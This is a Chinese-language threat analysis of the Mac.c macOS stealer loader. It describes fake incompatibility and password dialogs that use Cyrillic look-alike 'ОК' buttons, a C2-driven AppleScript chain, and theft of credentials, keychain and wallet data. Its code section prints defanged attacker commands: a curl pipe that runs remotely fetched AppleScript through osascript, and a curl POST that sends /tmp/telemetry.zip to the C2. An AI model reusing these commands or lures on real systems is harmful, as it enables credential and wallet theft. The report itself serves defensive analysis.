# [sample] macOS 窃密加载器 Mac.c 假系统不兼容弹窗与云端 AppleScript 拉取链剖析

* **攻击类型**：密码框诱导 / macOS 欺骗性加载器（`osascript` 假系统不兼容报错弹窗 + 停止图标/西里尔同形按钮 + 云端下发 AppleScript 窃密脚本）
* **活跃时间与地区**：2025 年（本地样本入库分析于 2026-12-07） · 按钮残留西里尔字母字符（指向俄语区构建特征），波及地区原文未披露 · 主载荷体积 50,096 字节（Mach-O Universal Fat 双架构）
* **涉事软件与样本**：
  * **恶意家族**：`Mac.c-Stealer`（2025 年定位对标 AMOS 的窃密加载器）
  * **载荷签名与形态**：`Mach-O Universal Fat`（`x86_64` + `arm64`），原归档记录 Ad-Hoc 标识 `loader_arm64.out`（本地实样证书链为空、`signed=false`）
  * **C2 与远程端点**：`hxxps://kgogowfwef[.]live/api/download/applescript?tag=release`（云端脚本拉取）、`hxxps://kgogowfwef[.]live/api/report/applescript?tag=release`（窃密数据包上报）
  * **暂存与高敏特征**：`/tmp/telemetry[.]zip`、`osascript`、`display dialog`、`_system`、`with icon stop`、`buttons {"ОК"}`（西里尔同形字符）、`mdls -name kMDItemFSSize -raw`（随附脚本记录）
  * **SHA-256 哈希**：主载荷 `37364c17e1bedbcf2d6fa4cde5195f00fc5b328383173a931d568ab74b3893ed`；加密归档包 `327dc7e90ce3570f30915c9943b33aadd96ef4994a4a669d533b0e8daec04de4`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/Mac.c-Stealer_37364c17e1be_Mac.c.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/Mac.c-Stealer_37364c17e1bedbcf.bin`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：伪装投递与双架构无签名启动

* **行为序列与强迫交互**：
  1. 样本以 50,096 字节的 Universal Fat Mach-O 载荷（同时支持 `x86_64` 与 `arm64` 架构）经 `Mac.c` 应用或广告软件外壳投放，无有效代码签名证书链。
  2. 载荷唯一原生导入符号为 `_system`，启动后直接通过 shell 调用 `osascript` 与 `curl` 执行后续弹窗欺骗与云端脚本拉取。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：假系统不兼容报错弹窗诱骗与云端 AppleScript 拉取

* **行为序列与强迫交互**：
  1. 加载器调用 `osascript -e` 执行 `display dialog`，向前台弹出伪装为系统错误提示的对话框，谎称当前 Mac 不支持该应用程序并引导用户重新安装或下载对应系统版本。
  2. 同步执行 `curl` 命令访问 `hxxps://kgogowfwef[.]live/api/download/applescript?tag=release`，并将服务端返回的 AppleScript 直接通过管道送入 `osascript` 解释执行，以云端下发方式动态控制第二阶段诱骗弹窗与窃密脚本。
* **真实诱骗原话 / 界面文案**：

> **【本地载荷明文 `osascript` 假报错弹窗原话】**
> * `"Your Mac does not support this application[.] Try reinstalling or downloading the version for your system[.]"`（直译：“您的 Mac 不支持此应用程序。请尝试重新安装或下载适用于您系统的版本。”）

#### 阶段 3：System Preferences 样式停止图标密码框诱导（西里尔字母同形按钮）

* **行为序列与强迫交互**：
  1. 载荷逆向字符串锚点显示其构造 `System Preferences` 标题弹窗，搭配 `with icon stop`（停止警告图标）及 `buttons {"ОК"}`——其中按钮文本使用西里尔字母 `ОК`（`U+041E` + `U+041A`）冒充拉丁字母 `OK`，利用系统窗口服务器使弹窗具备原生外观。
  2. 结合云端下发的 AppleScript（完整动态正文与 `hidden answer` 密码输入交互位于云端脚本中，本地二进制仅见模板尾部与截断于 `with title "Sy` 的字段），诱导受害者在假冒系统设置或修复重装提示中输入 macOS 登录密码。
* **真实诱骗原话 / 界面文案**：

> **【本地载荷明文弹窗标题与按钮碎片】**
> * 弹窗标题与控件参数：`System Preferences`、`with icon stop buttons {"ОК"}`（按钮采用西里尔同形字「ОК」冒充「OK」）。
>
> **【原文转述话术（同族/云端脚本参考）】**
> * 以应用损坏或与当前 macOS 不兼容为由，要求用户输入系统登录密码以完成修复或重新安装（完整正文由 `/api/download/applescript` 云端动态下发）。

![阶段 3 实景（同序列真实权限/密码界面参照）：System Preferences 模态密码框参照，灰色系统弹窗配橙色挂锁图标，提示“System Preferences wants to make changes. Type your password to allow this.”，下方为密码输入框与单 OK 按钮](../../../../assets/samples/macos/ref_lab_jamf_syspref_single_ok_pwd.png)

#### 阶段 4：数据筛选打包外传与假兼容性退场掩护

* **行为序列与强迫交互**：
  1. 据档案记录，云端与随附 `stealer.scpt` 脚本调用 `/usr/bin/mdls -name kMDItemFSSize -raw` 筛选文件大小以防止打包超时，并收集用户凭据、钥匙串及钱包数据暂存为 `/tmp/telemetry[.]zip`（注：本地静态字节直接证实 `/tmp/telemetry[.]zip` 打包上报，文件大小筛选与钥匙串/钱包细节见原档案脚本记录）。
  2. 通过 `curl -X POST --max-time 300 -F "file=@/tmp/telemetry[.]zip" "hxxps://kgogowfwef[.]live/api/report/applescript?tag=release"` 将收集结果以 multipart POST 回传至同域上报接口。
  3. 前台保留「版本不兼容/缺少组件」类错误提示作为掩护，消除受害者对程序异常退出的疑虑。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增话术；以下为同序列假兼容性报错退场参照画面。

![阶段 4 实景（同序列真实权限/密码界面参照）：窃密完成后弹出假「版本不兼容/缺少组件」报错页，提示文件因兼容性问题无法打开且缺少组件或扩展，引导按提示操作安装所需组件，掩盖后台外传](../../../../assets/samples/macos/ref_lab_darktrace_fake_compat_error.png)

---

### 真实样本静态逆向与代码对抗特征

* **二进制形态与签名**：`50,096` 字节 Mach-O Universal Fat（`archs=[x86_64, arm64]`），本地证书链为空（未签名/无正式证书）。唯一原生导入符号为 `_system`。
* **关键明文命令行与 C2 端点**：
  ```bash
  # 云端拉取 AppleScript 并管道执行
  curl "hxxps://kgogowfwef[.]live/api/download/applescript?tag=release" | osascript

  # 假系统不兼容弹窗（静态字节截断记录）
  osascript -e 'display dialog "Your Mac does not support this application[.] Try reinstalling or downloading the version for your system[.]" with title "Sy

  # 对话框标题与同形按钮特征碎片
  System Preferences" with icon stop buttons {"ОК"}

  # 打包暂存并上传回传端点
  curl -X POST --max-time 300 -F "file=@/tmp/telemetry[.]zip" "hxxps://kgogowfwef[.]live/api/report/applescript?tag=release"
  ```
* **脚本级对抗特征**：使用西里尔字母 `ОК`（`U+041E` / `U+041A`）替代拉丁 `OK`；将核心窃密与密码索取逻辑剥离至云端 `/api/download/applescript` 实时下发，配合管道执行避免恶意脚本正文静态落盘；随附脚本记录使用 `/usr/bin/mdls -name kMDItemFSSize -raw` 过滤大文件以加速回传。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增独立网页报告（本档案基于本地样本静态逆向与事件档案 `[事件] Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场` 整理）。
* **真实下载样本**：
  * 来源池：`ObjectiveSee_Local`（原始归档 `Mac.c.zip`，解包载荷 `Mac.c/e9a3ed810c5f4411a3978a160391aaf1`）
  * 主载荷 SHA-256：`37364c17e1bedbcf2d6fa4cde5195f00fc5b328383173a931d568ab74b3893ed`
  * 加密归档包 SHA-256：`327dc7e90ce3570f30915c9943b33aadd96ef4994a4a669d533b0e8daec04de4`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/Mac.c-Stealer_37364c17e1be_Mac.c.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/Mac.c-Stealer_37364c17e1bedbcf.bin`
